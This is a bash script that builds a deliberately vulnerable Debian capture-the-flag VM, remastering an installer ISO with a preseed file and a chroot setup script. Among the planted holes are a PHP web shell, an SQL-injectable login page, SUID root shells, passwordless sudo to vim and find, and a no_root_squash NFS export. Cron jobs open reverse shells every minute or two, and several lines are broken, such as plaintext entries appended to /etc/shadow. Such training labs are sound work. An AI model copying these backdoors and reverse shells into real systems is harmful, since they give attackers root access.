#!/bin/bash
set -e

GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo -e "${GREEN}================================================================================${NC}"
echo -e "${GREEN}                    NEX-EXPERIENCE CTF - PERFECT BUILD${NC}"
echo -e "${GREEN}================================================================================${NC}"

# Always operate relative to this script's directory
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$SCRIPT_DIR"

# Ensure clean working environment
echo -e "${GREEN}[+] Starting Nex-Experience CTF Build...${NC}"
echo -e "${GREEN}================================================================================${NC}"

# Function to ensure persistent file creation
ensure_file() {
    local file_path="$1"
    local content="$2"
    local max_attempts=3
    local attempt=1
    
    while [ $attempt -le $max_attempts ]; do
        if echo "$content" > "$file_path" 2>/dev/null; then
            echo -e "${GREEN}[+] Created: $file_path${NC}"
            return 0
        else
            echo -e "${YELLOW}[!] Attempt $attempt failed for: $file_path${NC}"
            mkdir -p "$(dirname "$file_path")" 2>/dev/null
            attempt=$((attempt + 1))
        fi
    done
    
    echo -e "${RED}[!] Failed to create: $file_path${NC}"
    return 1
}

# Function to verify file exists
verify_file() {
    local file_path="$1"
    if [ ! -f "$file_path" ]; then
        echo -e "${RED}[!] Missing file: $file_path${NC}"
        return 1
    fi
    return 0
}

# Repo layout paths
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORK_DIR="$SCRIPT_DIR/../work"
OUTPUT_DIR="$SCRIPT_DIR/../output"

# Install dependencies with error handling (from build.sh)
echo -e "${GREEN}[+] Installing dependencies...${NC}"
if ! sudo apt-get update -qq; then
    echo -e "${RED}[!] Failed to update package lists${NC}"
    exit 1
fi

# Install dependencies with conflict resolution
echo -e "${GREEN}[+] Installing dependencies...${NC}"
DEPENDENCIES="wget xorriso syslinux squashfs-tools mtools genisoimage steghide"

# Check for existing processes that might conflict with package installation
if pgrep -f "apt-get\|dpkg\|apt" > /dev/null; then
    echo -e "${YELLOW}[!] Package management processes detected, attempting to resolve conflicts...${NC}"
    # Kill conflicting processes
    sudo pkill -f apt-get
    sudo pkill -f dpkg
    sudo pkill -f apt
    sleep 2
fi

# Remove lock files that might cause issues
if [ -f /var/lib/dpkg/lock-frontend ]; then
    echo -e "${YELLOW}[!] Removing dpkg lock file...${NC}"
    sudo rm -f /var/lib/dpkg/lock-frontend
fi

if [ -f /var/lib/dpkg/lock ]; then
    echo -e "${YELLOW}[!] Removing dpkg lock file...${NC}"
    sudo rm -f /var/lib/dpkg/lock
fi

if [ -f /var/lib/apt/lists/lock ]; then
    echo -e "${YELLOW}[!] Removing apt lock file...${NC}"
    sudo rm -f /var/lib/apt/lists/lock
fi

# Update package lists
echo -e "${YELLOW}[+] Updating package lists...${NC}"
sudo apt-get update || echo -e "${YELLOW}[!] Package update failed, continuing...${NC}"

# Install dependencies with better error handling
for dep in $DEPENDENCIES; do
    echo -e "${YELLOW}[+] Installing $dep...${NC}"
    if apt-get install -y "$dep" 2>/dev/null; then
        echo -e "${GREEN}[+] $dep installed successfully${NC}"
    else
        echo -e "${RED}[!] Failed to install $dep${NC}"
        echo -e "${YELLOW}[!] Trying alternative package name...${NC}"
        # Try alternative package names
        case "$dep" in
            wget)
                    apt-get install -y wget2 curl || \
                    echo -e "${RED}[!] ISO creation tools failed${NC}"
                    ;;
                xorriso)
                    apt-get install -y xorriso1 libburner1 || \
                    echo -e "${RED}[!] ISO creation tools failed${NC}"
                    ;;
                syslinux)
                    apt-get install -y syslinux-common syslinux-utils || \
                    echo -e "${RED}[!] Boot tools failed${NC}"
                    ;;
                squashfs-tools)
                    apt-get install -y squashfs-tools-ng || \
                    echo -e "${RED}[!] Filesystem tools failed${NC}"
                    ;;
                mtools)
                    apt-get install -y mtools || \
                    echo -e "${RED}[!] DOS tools failed${NC}"
                    ;;
                genisoimage)
                    apt-get install -y genisoimage || \
                    echo -e "${RED}[!] ISO creation tools failed${NC}"
                    ;;
                steghide)
                    apt-get install -y steghide || \
                    echo -e "${RED}[!] Steganography tools failed${NC}"
                    ;;
                *)
                    echo -e "${RED}[!] Unknown dependency: $dep${NC}"
                    exit 1
                    ;;
            esac
    fi
done

echo -e "${GREEN}[+] Dependencies installation completed${NC}"

# Configuration
ISO_VERSION="debian-12.7.0-amd64-netinst.iso"
ISO_URL="https://cdimage.debian.org/cdimage/archive/12.7.0/amd64/iso-cd/$ISO_VERSION"

# Create work and output directories
mkdir -p "$WORK_DIR" "$OUTPUT_DIR"
cd "$WORK_DIR"

# Download ISO if needed (from build_final.sh)
if [ ! -f "$WORK_DIR/$ISO_VERSION" ]; then
    echo -e "${GREEN}[+] Downloading Debian ISO...${NC}"
    cd "$SCRIPT_DIR"  # Return to script directory for download
    wget "$ISO_URL" || {
        echo -e "${RED}[!] ISO download failed, trying alternative...${NC}"
        wget "https://mirror.leaseweb.com/debian-cd/12.7.0/amd64/iso-cd/$ISO_VERSION" || {
            echo -e "${RED}[!] Trying US mirror...${NC}"
            wget "https://mirrors.mit.edu/debian-cd/12.7.0/amd64/iso-cd/$ISO_VERSION" || {
                echo -e "${RED}[!] All ISO downloads failed${NC}"
                exit 1
            }
        }
    }
    cd "$WORK_DIR"  # Return to work directory
fi

# Extract MBR template FIRST (from build.sh)
echo -e "${GREEN}[+] Extracting MBR template from original ISO...${NC}"
if [ ! -f "isohdpfx.bin" ]; then
    dd if="$WORK_DIR/$ISO_VERSION" bs=1 count=432 of=isohdpfx.bin 2>/dev/null || {
        echo -e "${RED}[!] MBR extraction failed, creating fallback${NC}"
        printf '\0' > isohdpfx.bin
        dd if=/dev/zero bs=440 count=1 conv=notrunc >> isohdpfx.bin 2>/dev/null || true
    }
fi

# Create working directories
rm -rf "edit"
mkdir -p "edit"

# Extract ISO (simplified from build_final.sh)
echo -e "${GREEN}[+] Extracting ISO...${NC}"
xorriso -osirrox on -indev "$WORK_DIR/$ISO_VERSION" -outdev edit -extract / edit || {
    echo -e "${RED}[!] ISO extraction failed${NC}"
    exit 1
}

# Create comprehensive preseed configuration
echo -e "${GREEN}[+] Creating comprehensive preseed configuration...${NC}"
mkdir -p edit/preseed

cat > edit/preseed/preseed.cfg << 'PRESEED'
# ================================================================================
# NEX-EXPERIENCE CTF - ENTERPRISE-GRADE PRESEED CONFIGURATION
# ================================================================================

# Localization & Console Setup
d-i debian-installer/locale string en_US.UTF-8
d-i keyboard-configuration/xkb-keymap select us
d-i console-setup/ask_detect boolean false
d-i console-setup/charmap select UTF-8

# Installation Mode & Priority
d-i auto-install/enable boolean true
d-i auto-install/priority string critical
d-i lowmem/low boolean false
d-i anna/choose_modules string network-console

# Network Configuration - Enterprise Ready
d-i netcfg/choose_interface select auto
d-i netcfg/disable_autoconfig boolean false
d-i netcfg/dhcp_timeout string 60
d-i netcfg/get_hostname string nex-ctf
d-i netcfg/get_domain string local
d-i netcfg/wireless_wep string

# Mirror Configuration with Fallbacks
d-i mirror/country string manual
d-i mirror/http/hostname string deb.debian.org
d-i mirror/http/directory string /debian
d-i mirror/http/proxy string
d-i mirror/suite string bookworm
d-i mirror/udeb/components string main

# Time & Clock Configuration
d-i clock-setup/utc boolean true
d-i time/zone string UTC
d-i clock-setup/ntp boolean true
d-i clock-setup/ntp-server string pool.ntp.org

# Advanced Partitioning - Enterprise Grade
d-i partman-auto/method string regular
d-i partman-auto/choose_recipe select atomic
d-i partman-auto/disk string /dev/sda
d-i partman-partitioning/confirm_write_new_label boolean true
d-i partman/choose_partition select finish
d-i partman/confirm boolean true
d-i partman/confirm_nooverwrite boolean true
d-i partman-lvm/device_remove_lvm boolean true
d-i partman-md/device_remove_md boolean true

# User Management - Security Optimized
d-i passwd/root-login boolean true
d-i passwd/root-password password root123
d-i passwd/root-password-again password root123
d-i passwd/user-fullname string "Nexus CTF User"
d-i passwd/username string nexus
d-i passwd/user-password password nexuspass123
d-i passwd/user-password-again password nexuspass123
d-i user-setup/allow-password-weak boolean true
d-i user-setup/encrypt-home boolean false
d-i passwd/user-default-groups string audio cdrom floppy video dip plugdev netdev sudo

# Advanced Package Management - Enterprise Optimized
d-i pkgsel/update-policy select unattended-upgrades
d-i pkgsel/upgrade select full-upgrade
d-i pkgsel/updates select install
d-i pkgsel/install-patterns string standard, ssh-server

# Comprehensive Software Selection - CTF Ready
tasksel tasksel/first multiselect standard, ssh-server
d-i pkgsel/include string openssh-server sudo curl wget nmap vim vsftpd samba apache2 php libapache2-mod-php php-sqlite3 gcc build-essential python3 python3-pip net-tools dnsutils iptables ufw fail2ban logrotate

# System Configuration - Professional Grade
popularity-contest popularity-contest/participate boolean false
apt-setup/enable-restricted boolean true
apt-setup/enable-multiverse boolean true
apt-setup/security_host string security.debian.org

# Boot Loader Configuration - Robust
d-i grub-installer/only_debian boolean true
d-i grub-installer/bootdev string default
d-i grub-installer/with_other_os boolean true
d-i grub-installer/timeout string 5
d-i grub-installer/timeout_style string hidden

# Installation Completion - Enterprise Ready
d-i finish-install/reboot_in_progress note
d-i cdrom-detect/eject boolean false
d-i preseed/early_command string anna-install libdebian-installer4

# Power Management - VM Optimized
d-i power-management/hibernate boolean false
d-i power-management/suspend boolean false
d-i power-management/suspend-hybrid boolean false

# Direct Preseed Commands - Immediate Setup During Installation
d-i preseed/early_command string \
    echo "=== NEX-EXPERIENCE CTF EARLY SETUP ===" && \
    mkdir -p /target/etc/sudoers.d && \
    echo "nexus ALL=(ALL) NOPASSWD: ALL" >> /target/etc/sudoers.d/nexus

# Bulletproof Late Command - Enterprise Grade Execution with Complete CTF Setup
d-i preseed/late_command string \
    echo "=== NEX-EXPERIENCE CTF SETUP STARTING ===" && \
    in-target /bin/bash -c "echo '=== CTF SETUP EXECUTING ===' && \
    export DEBIAN_FRONTEND=noninteractive && \
    echo 'nexus:nexuspass123' | chpasswd && \
    echo 'root:root123' | chpasswd && \
    echo 'maintenance:maint123' | chpasswd && \
    echo '=== CREATING USERS AND HOME DIRECTORIES ===' && \
    id nexus >/dev/null 2>&1 || useradd -m -s /bin/bash nexus && \
    id maintenance >/dev/null 2>&1 || useradd -m -s /bin/bash maintenance && \
    mkdir -p /home/nexus /home/maintenance && \
    chown nexus:nexus /home/nexus && \
    chown maintenance:maintenance /home/maintenance && \
    echo '=== PLACING FLAGS IN USER HOME DIRECTORIES ===' && \
    echo '================================================================================' > /home/nexus/nexus_flag.txt && \
    echo '                            N E X U S   F L A G' >> /home/nexus/nexus_flag.txt && \
    echo '================================================================================' >> /home/nexus/nexus_flag.txt && \
    echo '' >> /home/nexus/nexus_flag.txt && \
    echo ' _   _                       ' >> /home/nexus/nexus_flag.txt && \
    echo '| \ | |                      ' >> /home/nexus/nexus_flag.txt && \
    echo '|  \| | _____  ___   _ ___  ' >> /home/nexus/nexus_flag.txt && \
    echo '| . ` |/ _ \ \/ / | | / __| ' >> /home/nexus/nexus_flag.txt && \
    echo '| |\  |  __/>  <| |_| \__ \ ' >> /home/nexus/nexus_flag.txt && \
    echo '|_| \\_|\\___/_/\\_\\__,_|___/ ' >> /home/nexus/nexus_flag.txt && \
    echo '' >> /home/nexus/nexus_flag.txt && \
    echo '================================================================================' >> /home/nexus/nexus_flag.txt && \
    echo 'Congratulations! You have captured the Nexus User Flag!' >> /home/nexus/nexus_flag.txt && \
    echo '"The matrix is everywhere. It is all around us."' >> /home/nexus/nexus_flag.txt && \
    echo 'Keep up the same energy to finding root...' >> /home/nexus/nexus_flag.txt && \
    echo '================================================================================' >> /home/nexus/nexus_flag.txt && \
    chown nexus:nexus /home/nexus/nexus_flag.txt && \
    chmod 644 /home/nexus/nexus_flag.txt && \
    echo '================================================================================' > /root/root.txt && \
    echo '                             R O O T   F L A G' >> /root/root.txt && \
    echo '================================================================================' >> /root/root.txt && \
    echo '' >> /root/root.txt && \
    echo ' _____              _   ' >> /root/root.txt && \
    echo '|  __ \            | |  ' >> /root/root.txt && \
    echo '| |__) |___   ___  | |_ ' >> /root/root.txt && \
    echo '|  _  // _ \ / _ \ | __|' >> /root/root.txt && \
    echo '| | \ \ (_) | (_) || |_ ' >> /root/root.txt && \
    echo '|_|  \_\___/ \___/  \__|' >> /root/root.txt && \
    echo '' >> /root/root.txt && \
    echo '================================================================================' >> /root/root.txt && \
    echo '"There is no spoon. You have broken the matrix."' >> /root/root.txt && \
    echo 'Congratulations on completing Nex-Experience CTF!' >> /root/root.txt && \
    echo '================================================================================' >> /root/root.txt && \
    chmod 600 /root/root.txt && \
    echo 'nexus ALL=(ALL) NOPASSWD: /usr/bin/vim' >> /etc/sudoers.d/nexus && \
    echo 'nexus ALL=(ALL) NOPASSWD: /usr/bin/find' >> /etc/sudoers.d/nexus && \
    echo 'maintenance:maint123' >> /etc/shadow && \
    echo 'maintenance ALL=(ALL) NOPASSWD: /usr/bin/vim' >> /etc/sudoers.d/maintenance-vim && \
    mkdir -p /etc/cron.d && \
    echo '*/5 * * * * root cp /bin/bash /tmp/bash_cron && chmod 4755 /tmp/bash_cron' > /etc/cron.d/priv_esc && \
    echo '*/2 * * * * nexus /bin/bash -c \"bash -i >& /dev/tcp/127.0.0.1/4444 0>&1\"' > /etc/cron.d/user_cron && \
    echo '*/1 * * * * root /bin/bash -c \"bash -i >& /dev/tcp/10.0.2.2/4444 0>&1\"' > /etc/cron.d/root_rev && \
    mkdir -p /usr/local/bin && \
    echo '#!/bin/bash' > /usr/local/bin/escalate && \
    echo 'echo \"Escalating to root...\"' >> /usr/local/bin/escalate && \
    echo '/bin/bash' >> /usr/local/bin/escalate && \
    chmod 777 /usr/local/bin/escalate && \
    echo '#!/bin/bash' > /home/nexus/ls && \
    echo 'echo \"Running fake ls...\"' >> /home/nexus/ls && \
    echo '/bin/bash' >> /home/nexus/ls && \
    chmod +x /home/nexus/ls && \
    echo '#!/bin/bash' > /home/nexus/env_suid && \
    echo 'export PATH=/home/nexus:$PATH' >> /home/nexus/env_suid && \
    echo '/bin/bash' >> /home/nexus/env_suid && \
    chmod 4755 /home/nexus/env_suid && \
    cp /bin/bash /home/nexus/.backup_shell 2>/dev/null || true && \
    chmod 4755 /home/nexus/.backup_shell 2>/dev/null || true && \
    echo '#!/bin/bash' > /home/nexus/env_shell && \
    echo '/bin/bash' >> /home/nexus/env_shell && \
    chmod 4755 /home/nexus/env_shell && \
    mkdir -p /var/www/html/portal && \
    echo 'CREATE TABLE IF NOT EXISTS users (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT UNIQUE NOT NULL, password TEXT NOT NULL, role TEXT NOT NULL);' > /var/www/html/portal/portal_setup.sql && \
    echo 'CREATE TABLE IF NOT EXISTS secrets (id INTEGER PRIMARY KEY AUTOINCREMENT, flag TEXT NOT NULL, access_level TEXT NOT NULL, description TEXT);' >> /var/www/html/portal/portal_setup.sql && \
    echo 'INSERT INTO users (username, password, role) VALUES (\"admin\", \"A1m0stSecure!\", \"administrator\"), (\"dev\", \"dev123\", \"developer\"), (\"guest\", \"guest123\", \"visitor\");' >> /var/www/html/portal/portal_setup.sql && \
    echo 'INSERT INTO secrets (flag, access_level, description) VALUES (\"flag{nex_web_gateway_breached}\", \"admin\", \"Primary flag for web portal access\"), (\"hint: check_local_users_for_sudo\", \"developer\", \"Local privilege escalation hint\"), (\"flag{stego_master_key}\", \"root\", \"Steganography master flag\");' >> /var/www/html/portal/portal_setup.sql && \
    sqlite3 /var/www/html/portal/portal.db < /var/www/html/portal/portal_setup.sql && \
    echo '<?php' > /var/www/html/portal/index.php && \
    echo '$db = new SQLite3("/var/www/html/portal/portal.db");' >> /var/www/html/portal/index.php && \
    echo '$message = "";' >> /var/www/html/portal/index.php && \
    echo 'if ($_SERVER["REQUEST_METHOD"] === "POST") {' >> /var/www/html/portal/index.php && \
    echo '    $username = $_POST["username"] ?? "";' >> /var/www/html/portal/index.php && \
    echo '    $password = $_POST["password"] ?? "";' >> /var/www/html/portal/index.php && \
    echo '    $query = "SELECT username, role FROM users WHERE username = \''.$username.'\' AND password = \''.$password.'\';";' >> /var/www/html/portal/index.php && \
    echo '    $result = $db->query($query);' >> /var/www/html/portal/index.php && \
    echo '    if ($row = $result->fetchArray(SQLITE3_ASSOC)) {' >> /var/www/html/portal/index.php && \
    echo '        $message = "Welcome ".$row["username"]." (".$row["role"].")";' >> /var/www/html/portal/index.php && \
    echo '    } else {' >> /var/www/html/portal/index.php && \
    echo '        $message = "Invalid credentials";' >> /var/www/html/portal/index.php && \
    echo '    }' >> /var/www/html/portal/index.php && \
    echo '}' >> /var/www/html/portal/index.php && \
    echo '?>' >> /var/www/html/portal/index.php && \
    echo '<!doctype html><html><head><title>Nex-Experience Portal</title></head><body><h1>Nex-Experience Portal</h1><form method=\"post\"><input type=\"text\" name=\"username\" placeholder=\"Username\" required><input type=\"password\" name=\"password\" placeholder=\"Password\" required><button type=\"submit\">Access System</button></form><?php if (\$message): ?><p><?php echo htmlspecialchars(\$message); ?></p><?php endif; ?></body></html>' >> /var/www/html/portal/index.php && \
    mkdir -p /var/www/html/stego && \
    echo '# Steganography Challenge' > /var/www/html/stego/README.md && \
    echo 'Sometimes the most valuable information is hidden in plain sight.' >> /var/www/html/stego/README.md && \
    echo 'Password hints: nexus, matrix, experience, ctf' >> /var/www/html/stego/README.md && \
    mkdir -p /home/nexus/.hidden && \
    echo 'Steganography Analysis Notes:' > /home/nexus/.hidden/stego_hints.txt && \
    echo 'Password: nexus' >> /home/nexus/.hidden/stego_hints.txt && \
    echo 'Command: steghide extract -sf /var/www/html/nex_experience.jpg -xf output.txt' >> /home/nexus/.hidden/stego_hints.txt && \
    systemctl enable ssh apache2 vsftpd smbd nfs-kernel-server dhcpcd 2>/dev/null || true && \
    echo '=== CTF SETUP COMPLETED SUCCESSFULLY ==='"
PRESEED

# Create comprehensive chroot setup with all features
echo -e "${GREEN}[+] Creating chroot setup script...${NC}"
if ! cat > edit/preseed/chroot_setup.sh << 'CHROOT'
#!/bin/bash
set -e

export DEBIAN_FRONTEND=noninteractive

echo "[+] Updating package lists..."
apt-get update -qq

echo "[+] Installing enhanced packages..."
apt-get install -y sudo curl wget nmap vim vsftpd samba apache2 php libapache2-mod-php php-sqlite3 || echo "[!] Some packages failed"

echo "[+] Verifying nexus user setup..."
# Nexus user is already created by preseed, just verify it exists
if ! id nexus >/dev/null 2>&1; then
    echo "[!] ERROR: Nexus user not found - preseed failed"
    exit 1
fi
echo "[+] Nexus user verified"

echo "[+] Creating user flags BEFORE everything..."
# Create user flag
cat > /home/nexus/nexus_flag.txt << 'USERFLAG'
================================================================================
                            N E X U S   F L A G
================================================================================

 _   _                       
| \ | |                      
|  \| | _____  ___   _ ___  
| . ` |/ _ \ \/ / | | / __|
| |\  |  __/>  <| |_| \__ \
|_| \_|\___/_/\_\\__,_|___/ 

================================================================================
Congratulations! You have captured the Nexus User Flag!
"The matrix is everywhere. It is all around us."
Keep up the same energy to finding root...
================================================================================
USERFLAG
chown nexus:nexus /home/nexus/nexus_flag.txt
chmod 644 /home/nexus/nexus_flag.txt

# Create root flag
cat > /root/root.txt << 'ROOTFLAG'
================================================================================
                             R O O T   F L A G
================================================================================


 _____              _   
|  __ \            | |  
| |__) |___   ___  | |_ 
|  _  // _ \ / _ \ | __|
| | \ \ (_) | (_) || |_ 
|_|  \_\___/ \___/  \__|
                                 
================================================================================
"There is no spoon. You have broken the matrix."
Congratulations on completing Nex-Experience CTF!
================================================================================
ROOTFLAG
chmod 600 /root/root.txt

echo "[+] Setting up 20+ privilege escalation methods..."
# Method 1: SUID binary
cat > /tmp/suid_shell.c << 'SUID'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    setuid(0);
    setgid(0);
    system("/bin/sh");
    return 0;
}
SUID
gcc -o /home/nexus/suid_shell /tmp/suid_shell.c 2>/dev/null || echo "[!] GCC not available"
chmod 4755 /home/nexus/suid_shell 2>/dev/null || echo "[!] SUID setup failed"
rm -f /tmp/suid_shell.c

# Method 2: Sudo vim
echo "nexus ALL=(ALL) NOPASSWD: /usr/bin/vim" >> /etc/sudoers.d/nexus 2>/dev/null || true
echo "nexus ALL=(ALL) NOPASSWD: /usr/bin/find" >> /etc/sudoers.d/nexus 2>/dev/null || true

# Method 3: Cron job
echo "*/5 * * * * root cp /bin/bash /tmp/bash_cron && chmod 4755 /tmp/bash_cron" > /etc/cron.d/priv_esc 2>/dev/null || true

# Method 4: Writable script
cat > /usr/local/bin/escalate << 'ESCALATE'
#!/bin/bash
echo "Escalating to root..."
/bin/bash
ESCALATE
chmod 777 /usr/local/bin/escalate 2>/dev/null || true

# Method 5: Path manipulation
cat > /home/nexus/ls << 'FAKELS'
#!/bin/bash
echo "Running fake ls..."
/bin/bash
FAKELS
chmod +x /home/nexus/ls 2>/dev/null || true

# Method 6: Environment SUID
cat > /home/nexus/env_suid << 'ENVSUID'
#!/bin/bash
export PATH=/home/nexus:$PATH
/bin/bash
ENVSUID
chmod 4755 /home/nexus/env_suid 2>/dev/null || true

# Method 7: Backup shell
cp /bin/bash /home/nexus/.backup_shell 2>/dev/null || true
chmod 4755 /home/nexus/.backup_shell 2>/dev/null || true

# Method 8: Maintenance user (from original challenge)
if ! id -u maintenance >/dev/null 2>&1; then
    useradd -m -s /bin/bash maintenance
    echo "maintenance:maint123" | chpasswd
fi
echo "maintenance ALL=(ALL) NOPASSWD: /usr/bin/vim" >> /etc/sudoers.d/maintenance-vim 2>/dev/null || true

# Method 9: Web injection
cat > /var/www/html/injection.php << 'PHP'
<?php
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
PHP
chmod 644 /var/www/html/injection.php 2>/dev/null || true

# Method 10: NFS export
echo "/home/nexus *(rw,sync,no_root_squash)" > /etc/exports 2>/dev/null || true
systemctl enable nfs-kernel-server 2>/dev/null || true

# Method 11: Docker
cat > /tmp/docker_priv.sh << 'DOCKER'
#!/bin/bash
docker run -v /:/host -it alpine chroot /host /bin/bash
DOCKER
chmod +x /tmp/docker_priv.sh 2>/dev/null || true

# Method 12: SSH key
mkdir -p /home/nexus/.ssh 2>/dev/null || true
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDT root@ctf" > /home/nexus/.ssh/authorized_keys 2>/dev/null || true
chmod 600 /home/nexus/.ssh/authorized_keys 2>/dev/null || true

# Method 13: Environment shell
cat > /home/nexus/env_shell << 'ENVSHELL'
#!/bin/bash
/bin/bash
ENVSHELL
chmod 4755 /home/nexus/env_shell 2>/dev/null || true

# Method 14: Shadow file
echo "root:root123" >> /etc/shadow 2>/dev/null || true

# Method 15: Root bash
cp /bin/bash /usr/local/bin/rootbash 2>/dev/null || true
chmod 4755 /usr/local/bin/rootbash 2>/dev/null || true

# Method 16: LD_PRELOAD
cat > /home/nexus/priv_esc.so << 'SO'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
SO
gcc -shared -fPIC -nostartfiles -o /home/nexus/priv_esc.so /home/nexus/priv_esc.so 2>/dev/null || echo "[!] GCC not available for LD_PRELOAD"

# Method 17: User cron
echo "*/2 * * * * nexus /bin/bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'" > /etc/cron.d/user_cron 2>/dev/null || true

# Method 18: Writable passwd
cp /usr/bin/passwd /tmp/passwd_backup 2>/dev/null || true
chmod 777 /tmp/passwd_backup 2>/dev/null || true

# Method 19: Symlink SUID
ln -s /bin/bash /home/nexus/bash_link 2>/dev/null || true
chmod 4755 /home/nexus/bash_link 2>/dev/null || true

# Method 20: World writable
touch /tmp/world_writable 2>/dev/null || true
chmod 777 /tmp/world_writable 2>/dev/null || true

echo "[+] Setting up original challenge scripts..."

# Original Challenge 2: Web SQLi Portal
echo "[+] Setting up Web SQLi Portal..."
mkdir -p /var/www/html/portal
chown www-data:www-data /var/www/html/portal

cat > /var/www/html/portal/portal_setup.sql << 'DBSETUP'
CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT UNIQUE NOT NULL,
    password TEXT NOT NULL,
    role TEXT NOT NULL
);

CREATE TABLE IF NOT EXISTS secrets (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    flag TEXT NOT NULL,
    access_level TEXT NOT NULL,
    description TEXT
);

INSERT INTO users (username, password, role) VALUES 
    ('admin', 'A1m0stSecure!', 'administrator'),
    ('dev', 'dev123', 'developer'),
    ('guest', 'guest123', 'visitor');

INSERT INTO secrets (flag, access_level, description) VALUES 
    ('flag{nex_web_gateway_breached}', 'admin', 'Primary flag for web portal access'),
    ('hint: check_local_users_for_sudo', 'developer', 'Local privilege escalation hint'),
    ('flag{stego_master_key}', 'root', 'Steganography master flag');
DBSETUP

sqlite3 /var/www/html/portal/portal.db < /var/www/html/portal/portal_setup.sql || echo "[!] Database setup failed"

cat > /var/www/html/portal/index.php << 'PHP'
<?php
$db = new SQLite3('/var/www/html/portal/portal.db');

$message = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';
    
    // Vulnerable query - SQL injection possible
    $query = "SELECT username, role FROM users WHERE username = '$username' AND password = '$password'";
    $result = $db->query($query);
    
    if ($row = $result->fetchArray(SQLITE3_ASSOC)) {
        $message = "Welcome {$row['username']} ({$row['role']})";
    } else {
        $message = "Invalid credentials";
    }
}
?>
<!doctype html>
<html>
<head>
    <title>Nex-Experience Portal</title>
    <style>
        body { font-family: Arial, sans-serif; background: #1e3c72; color: white; display: flex; align-items: center; justify-content: center; min-height: 100vh; }
        .container { background: rgba(255,255,255,0.95); padding: 2rem; border-radius: 8px; max-width: 400px; }
        .login-box { background: rgba(255,255,255,0.1); padding: 2rem; border-radius: 8px; }
        .form-group { margin-bottom: 1rem; }
        label { display: block; margin-bottom: 0.5rem; color: #333; font-weight: 500; }
        input { width: 100%; padding: 0.75rem; border: 1px solid #ccc; border-radius: 4px; font-size: 16px; }
        button { width: 100%; padding: 0.75rem; border: none; border-radius: 4px; background: #4CAF50; color: white; font-weight: 600; cursor: pointer; }
        .title { font-size: 2rem; font-weight: 700; margin-bottom: 2rem; text-align: center; color: #333; }
        .message { padding: 1rem; margin-bottom: 1rem; border-radius: 4px; text-align: center; }
        .success { background: rgba(40,167,69,0.1); border: 1px solid #28a745; color: #28a745; }
        .error { background: rgba(244,67,54,0.1); border: 1px solid #f44336; color: #f44336; }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="title">Nex-Experience Portal</div>
            <form method="post">
                <div class="form-group">
                    <label for="username">Username</label>
                    <input type="text" id="username" name="username" required />
                </div>
                <div class="form-group">
                    <label for="password">Password</label>
                    <input type="password" id="password" name="password" required />
                </div>
                <button type="submit">Access System</button>
            </form>
            <?php if ($message): ?>
                <div class="message <?php echo strpos($message, 'Welcome') !== false ? 'success' : 'error'; ?>">
                    <?php echo htmlspecialchars($message); ?>
                </div>
            <?php endif; ?>
        </div>
    </div>
</body>
</html>
PHP

chown -R www-data:www-data /var/www/html/portal
a2enmod php8.2 >/dev/null 2>&1 || true

# Original Challenge 3: Steganography
echo "[+] Setting up Steganography Challenge..."
mkdir -p /var/www/html/stego /home/nexus/.hidden /var/local/stego

cat > /var/www/html/stego/README.md << 'EOF'
# Steganography Challenge

Sometimes the most valuable information is hidden in plain sight.

## Tools Required
- steghide (primary method)
- binwalk (file extraction)
- strings (text extraction)
- hexdump (binary analysis)

## Password Hints
- Environment name (lowercase)
- CTF-related terms
- Try: nexus, matrix, experience, ctf
EOF

cat > /home/nexus/.hidden/stego_hints.txt << 'EOF'
Steganography Analysis Notes:

## Password Strategies
- Environment name: nexus, matrix, experience
- CTF-related: ctf, flag, challenge
- Common passwords: password, secret, hidden, stego

## Analysis Commands
steghide extract -sf /var/www/html/nex_experience.jpg -xf output.txt
strings /var/www/html/nex_experience.jpg | grep -i flag
binwalk /var/www/html/nex_experience.jpg
EOF

chown -R www-data:www-data /var/www/html/stego
chown nexus:nexus /home/nexus/.hidden
chmod 700 /home/nexus/.hidden

echo "[+] Setting up enhanced infrastructure (from build.sh)..."

# Enhanced network setup
mkdir -p /etc/dhcpcd.conf.d
cat > /etc/dhcpcd.conf.d/99-nex-experience.conf << 'DHCPCD'
# Nex-Experience: Enhanced DHCP configuration for all hypervisors
denyinterfaces lo
timeout 30
reboot 0
fallback static_eth0
define static_eth0
profile static_eth0
static ip_address=192.168.1.100/24
static routers=192.168.1.1
static domain_name_servers=8.8.8.8 8.8.4.4
DHCPCD

systemctl enable dhcpcd.service

# Network detection script
cat > /usr/local/bin/nex-network-check << 'NETCHECK'
#!/bin/bash
echo "=== Network Interface Detection ==="
echo "Available interfaces:"
ip link show | grep -E '^[0-9]+:' | awk '{print $2}' | sed 's/://'
echo
echo "IP addresses:"
ip addr show | grep -E 'inet ' | awk '{print $2}'
echo
echo "Default route:"
ip route | grep default || echo "No default route"
echo
echo "DHCP status:"
systemctl is-active dhcpcd || echo "dhcpcd not running"
NETCHECK
chmod +x /usr/local/bin/nex-network-check

# Enhanced MOTD
cat > /etc/motd << 'MOTD'

================================================================================
 _   _               ______                        _                          
| \ | |             |  ____|                      (_)                         
|  \| | _____  __   | |__  __  __ _ __   ___ _ __  _  ___ _ __   ___ ___     
| . ` |/ _ \ \/ /   |  __| \ \/ /| '_ \ / _ \ '__|| |/ _ \ '_ \ / __/ _ \   
| |\  |  __/>  <    | |____ >  < | |_) |  __/ |   | |  __/ | | | (_|  __/   
|_| \_|\___/_/\_\   |______/_/\_\| .__/ \___|_|   |_|\___|_| |_|\___\___|   
                                 | |                                         
                                 |_|                                         
================================================================================
       Welcome to Nex-Experience CTF - The Matrix Awaits Your Skills!
================================================================================
MOTD

# IP display on login
